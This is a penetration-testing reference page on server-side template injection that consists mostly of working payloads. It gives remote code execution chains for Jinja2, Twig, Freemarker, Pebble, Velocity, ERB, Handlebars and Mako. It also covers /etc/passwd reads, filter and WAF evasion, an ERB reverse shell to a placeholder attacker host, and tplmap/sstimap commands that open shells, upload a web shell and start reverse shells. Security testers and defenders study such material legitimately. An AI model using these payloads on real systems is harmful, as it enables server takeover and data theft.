# Server-Side Template Injection (SSTI)

> **OWASP Mapping:** WSTG-INPV-18 — Testing for Server-Side Template Injection
> **OWASP Top 10:** A03:2021 — Injection
> **CWE:** CWE-1336
> **Detection Risk:** Medium
> **Impact Risk:** Critical

---

## Strategic Overview

Server-Side Template Injection occurs when user input is embedded into a server-side template and processed by the template engine, rather than being passed as data to the template. This distinction is critical: safe usage passes user input as template variables, while vulnerable usage concatenates user input into the template string itself.

SSTI frequently leads to Remote Code Execution (RCE) because template engines are designed to be powerful, often providing access to the underlying language runtime. Even "sandboxed" template engines have historically been bypassed.

Common vulnerable patterns include custom error pages with user-controlled messages, email template builders, CMS systems with user-editable templates, report generators, and any feature that renders user-supplied text through a template engine.

## Technical Deep-Dive

### Template Engine Identification

#### Step 1: Confirm Template Processing

Inject mathematical expressions in various template syntaxes:

```
# Polyglot probe — tests multiple engines at once
${{<%[%'"}}%\.

# Individual probes
{{7*7}}          -> 49  (Jinja2, Twig, Handlebars, Nunjucks)
${7*7}           -> 49  (Freemarker, Velocity, Mako, EL)
#{7*7}           -> 49  (Pebble, Thymeleaf, Ruby ERB)
<%= 7*7 %>       -> 49  (ERB, EJS)
{{= 7*7}}        -> 49  (doT.js)
#set($x=7*7)${x} -> 49 (Velocity)
{7*7}            -> 49  (Smarty)
```

#### Step 2: Template Engine Decision Tree

```
Input: {{7*7}}
  |
  +-- Output: 49
  |     |
  |     +-- Input: {{7*'7'}}
  |           |
  |           +-- Output: 7777777   --> Jinja2 (Python)
  |           |
  |           +-- Output: 49        --> Twig (PHP)
  |           |
  |           +-- Output: Error/Nothing --> Try {{self}}
  |                 |
  |                 +-- Output contains TemplateReference --> Jinja2
  |                 |
  |                 +-- Error --> Nunjucks / other
  |
  +-- Output: {{7*7}} (literal)
        |
        +-- Input: ${7*7}
              |
              +-- Output: 49
              |     |
              |     +-- Input: ${class.getClass().forName("java.lang.Runtime")}
              |           |
              |           +-- Works --> Freemarker/Velocity/EL (Java)
              |           |
              |           +-- Error --> Mako (Python) / Other
              |
              +-- Output: ${7*7} (literal)
                    |
                    +-- Input: <%= 7*7 %>
                          |
                          +-- Output: 49 --> ERB (Ruby) or EJS (Node.js)
                          |
                          +-- Literal --> Not template injection
```

### Jinja2 (Python) Exploitation

Jinja2 is used with Flask, Django (less common), and many Python web frameworks.

#### Detection

```python
{{7*7}}            # 49
{{config}}         # Dumps Flask config (contains SECRET_KEY)
{{self}}           # TemplateReference object
{{request}}        # Flask request object
{{g}}              # Flask global object
```

#### Method Resolution Order (MRO) Chain to RCE

```python
# Step 1: Access the string class
{{''.__class__}}
# <class 'str'>

# Step 2: Traverse MRO to object base class
{{''.__class__.__mro__}}
# (<class 'str'>, <class 'object'>)

# Step 3: Access object's subclasses
{{''.__class__.__mro__[1].__subclasses__()}}
# Returns list of all loaded classes

# Step 4: Find useful class (subprocess.Popen, os._wrap_close, etc.)
# Index varies by Python version — search the subclass list

# Common RCE chains:
# Find subprocess.Popen
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()}}

# Find os._wrap_close (usually available)
{{''.__class__.__mro__[1].__subclasses__()[INDEX].__init__.__globals__['popen']('id').read()}}

# Using config object (Flask)
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Using request object
{{request.__class__.__mro__[3].__subclasses__()}}
{{request.application.__self__._get_data_for_json.__globals__['json'].JSONEncoder.__init__.__globals__['os'].popen('id').read()}}

# Using lipsum (Flask built-in)
{{lipsum.__globals__['os'].popen('id').read()}}

# Using cycler
{{cycler.__init__.__globals__.os.popen('id').read()}}

# Using joiner
{{joiner.__init__.__globals__.os.popen('id').read()}}

# Using namespace
{{namespace.__init__.__globals__.os.popen('id').read()}}
```

#### Jinja2 Filter Bypass

```python
# If _ (underscore) is blocked
{{request|attr('__class__')}}
{{request|attr('\x5f\x5fclass\x5f\x5f')}}

# If . (dot) is blocked
{{request['__class__']}}
{{request|attr('__class__')}}

# If [] is blocked
{{request.__class__}}
{{request|attr('__class__')}}

# If specific keywords blocked
{% set x = 'o'+'s' %}
{% set cmd = request.args.cmd %}   # pass via GET parameter
{{().__class__.__bases__[0].__subclasses__()[INDEX].__init__.__globals__[x].popen(cmd).read()}}

# Hex encoding
{{''['\x5f\x5fclass\x5f\x5f']}}

# Using format string
{{('%c'*9)%(95,95,99,108,97,115,115,95,95)}}  # __class__
```

### Twig (PHP) Exploitation

Used with Symfony and other PHP frameworks.

#### Detection

```php
{{7*7}}       # 49
{{7*'7'}}     # 49 (Twig evaluates both as numbers)
{{dump()}}    # Dumps all variables
```

#### RCE Chains

```php
# Twig 1.x (deprecated but still found)
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}

# Twig 2.x/3.x
# The _self approach was patched, but alternative methods exist:

# Using the filter function
{{['id']|filter('system')}}
{{['cat /etc/passwd']|filter('exec')}}

# Using map
{{['id']|map('system')}}
{{[0]|map('system','id')}}

# Using reduce
{{[0]|reduce('system','id')}}

# Using sort with callback
{{['id',0]|sort('system')}}

# File read
{{'/etc/passwd'|file_get_contents}}

# Source code disclosure
{{_self.env.getLoader().getSourceContext(_self.getTemplateName()).getCode()}}
```

### Freemarker (Java) Exploitation

Used with Apache Struts, Spring Boot, and other Java frameworks.

```java
// Detection
${7*7}                    // 49
<#assign x=7*7>${x}      // 49
${.version}               // Freemarker version

// RCE — Execute method
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

// RCE — ObjectConstructor
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder",["id"]).start().inputStream.text}

// RCE — JythonRuntime
<#assign jr="freemarker.template.utility.JythonRuntime"?new()>
<@jr>import os; os.system("id")</@jr>

// File read
<#assign is=object?api.class.getResourceAsStream("/etc/passwd")>
${is.text}

// Newer Freemarker (2.3.17+) — API built-in
${"freemarker.template.utility.Execute"?new()("id")}
```

### Pebble (Java) Exploitation

```java
// Detection
#{7*7}        // 49
{{7*7}}       // 49

// RCE
{% set cmd = 'id' %}
{% set bytes = (1).TYPE.forName('java.lang.Runtime').methods[6].invoke(null,null).exec(cmd) %}
{{ (1).TYPE.forName('java.io.BufferedReader').getDeclaredConstructor((1).TYPE.forName('java.io.Reader')).newInstance((1).TYPE.forName('java.io.InputStreamReader').getDeclaredConstructor((1).TYPE.forName('java.io.InputStream')).newInstance(bytes.inputStream)).readLine() }}

// Shorter chain
{{ beans.get('environment').resolveRequiredPlaceholders('${T(java.lang.Runtime).getRuntime().exec("id")}') }}
```

### Velocity (Java) Exploitation

```java
// Detection
#set($x = 7*7)${x}       // 49
$class.inspect("java.lang.Runtime")

// RCE
#set($e="")
#set($rt=$e.class.forName("java.lang.Runtime"))
#set($getRuntime=$rt.getMethod("getRuntime",null))
#set($runtime=$getRuntime.invoke(null,null))
#set($exec=$rt.getMethod("exec",$e.class))
#set($process=$exec.invoke($runtime,"id"))
#set($reader=$process.inputStream)
#foreach($i in [1..$reader.available()])$reader.read()#end

// Shorter with ClassTool (Velocity Tools)
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id").inputStream.text
```

### ERB (Ruby) Exploitation

```ruby
# Detection
<%= 7*7 %>                # 49
<%= self %>               # main

# RCE
<%= system("id") %>
<%= `id` %>
<%= IO.popen("id").read %>
<%= require 'open3'; Open3.capture2("id")[0] %>

# File read
<%= File.read("/etc/passwd") %>
<%= IO.read("/etc/passwd") %>

# Reverse shell
<%= system("bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'") %>
```

### Handlebars (JavaScript) Exploitation

```javascript
// Detection
{{7*7}}                   // 49 or literal depending on version

// RCE (requires prototype pollution or helper access)
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id')"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}

// If URL-based template inclusion is possible
{{> /etc/passwd}}
```

### Mako (Python) Exploitation

```python
# Detection
${7*7}                    # 49

# RCE
${__import__('os').popen('id').read()}

# Alternative
<%
import os
x = os.popen('id').read()
%>
${x}

# File read
${open('/etc/passwd').read()}
```

### Sandbox Escape Techniques

#### General Approach

1. Identify available objects and their methods
2. Walk the class hierarchy to find useful classes
3. Use introspection to discover global namespaces
4. Access `os`, `subprocess`, `Runtime`, or equivalent
5. Chain through allowed operations to reach restricted functionality

#### Python Sandbox Escapes (Jinja2)

```python
# Enumerate subclasses to find useful ones
{% for cls in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'warning' in cls.__name__ %}
    {{cls.__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}
  {% endif %}
{% endfor %}

# Using builtins
{{request.__class__.__mro__[3].__subclasses__()[INDEX].__init__.__globals__['__builtins__']['eval']('__import__("os").popen("id").read()')}}
```

#### Java Sandbox Escapes

```java
// Access Runtime through reflection
${T(java.lang.Class).forName("java.lang.Runtime").getMethod("exec",T(java.lang.String)).invoke(T(java.lang.Class).forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}

// Using ProcessBuilder
${T(java.lang.ProcessBuilder).getDeclaredConstructors()[0].newInstance(new java.util.ArrayList(java.util.Arrays.asList("id"))).start().inputStream.text}
```

### Burp Suite Integration

- **Scanner:** Burp's active scanner includes SSTI detection rules that inject mathematical expressions and check for computed output
- **Repeater:** Manual payload testing with full response analysis
  - Start with detection probes, then escalate to RCE chains
- **Hackvertor extension:** Encode/transform payloads for filter bypass
  - URL encoding, hex encoding, Unicode escaping
- **Intruder:** Fuzz multiple parameters with SSTI polyglot payloads
  - Use a comprehensive payload list covering all template engines

### Tools

#### tplmap

```bash
# Automated SSTI detection and exploitation
tplmap -u "http://target.com/page?name=test"

# POST parameter
tplmap -u "http://target.com/page" -d "name=test"

# Specify engine
tplmap -u "http://target.com/page?name=test" -e jinja2

# OS command execution
tplmap -u "http://target.com/page?name=test" --os-cmd "id"

# Interactive shell
tplmap -u "http://target.com/page?name=test" --os-shell

# File read/write
tplmap -u "http://target.com/page?name=test" --os-read /etc/passwd
tplmap -u "http://target.com/page?name=test" --os-write /tmp/shell.php --upload shell.php
```

#### SSTImap

```bash
# Modern alternative to tplmap
sstimap -u "http://target.com/page?name=test"
sstimap -u "http://target.com/page" -d "name=test"
sstimap -u "http://target.com/page?name=test" --os-cmd id
sstimap -u "http://target.com/page?name=test" --os-shell
sstimap -u "http://target.com/page?name=test" -e jinja2 --reverse-shell ATTACKER_IP PORT
```

## Detection & Mitigation Awareness

**Detection indicators:**
- WAF rules matching template syntax characters (`{{`, `${`, `<%`, `#set`, `#assign`)
- Application-level logging capturing template rendering errors
- Anomaly detection on input containing class references, MRO chains, or reflection calls
- IDS signatures for known SSTI payloads

**Evasion considerations:**
- Use alternative Jinja2 objects (lipsum, cycler, joiner) if request/config are blocked
- Hex-encode underscores and dots in Python chains
- Use `|attr()` filter in Jinja2 to bypass dot notation restrictions
- Split keywords across variables using `~` (Jinja2 concatenation)
- Template comments can sometimes bypass WAF: `{# comment #}{{payload}}`

## Cross-References

- [Payload Mutation](../13-waf-and-filter-evasion/payload-mutation.md) — WAF bypass techniques for SSTI payloads
- [Expression Language Injection](expression-language-injection.md) — Related Java EL injection techniques
- [Command Injection](command-injection.md) — Post-exploitation after SSTI RCE

## References

- OWASP Testing Guide: WSTG-INPV-18
- PortSwigger Research: Server-Side Template Injection
- James Kettle: "Server-Side Template Injection: RCE for the Modern Web App" (BlackHat 2015)
- PayloadsAllTheThings: Server Side Template Injection
- HackTricks: SSTI
- tplmap: https://github.com/epinna/tplmap
- SSTImap: https://github.com/vladko312/SSTImap
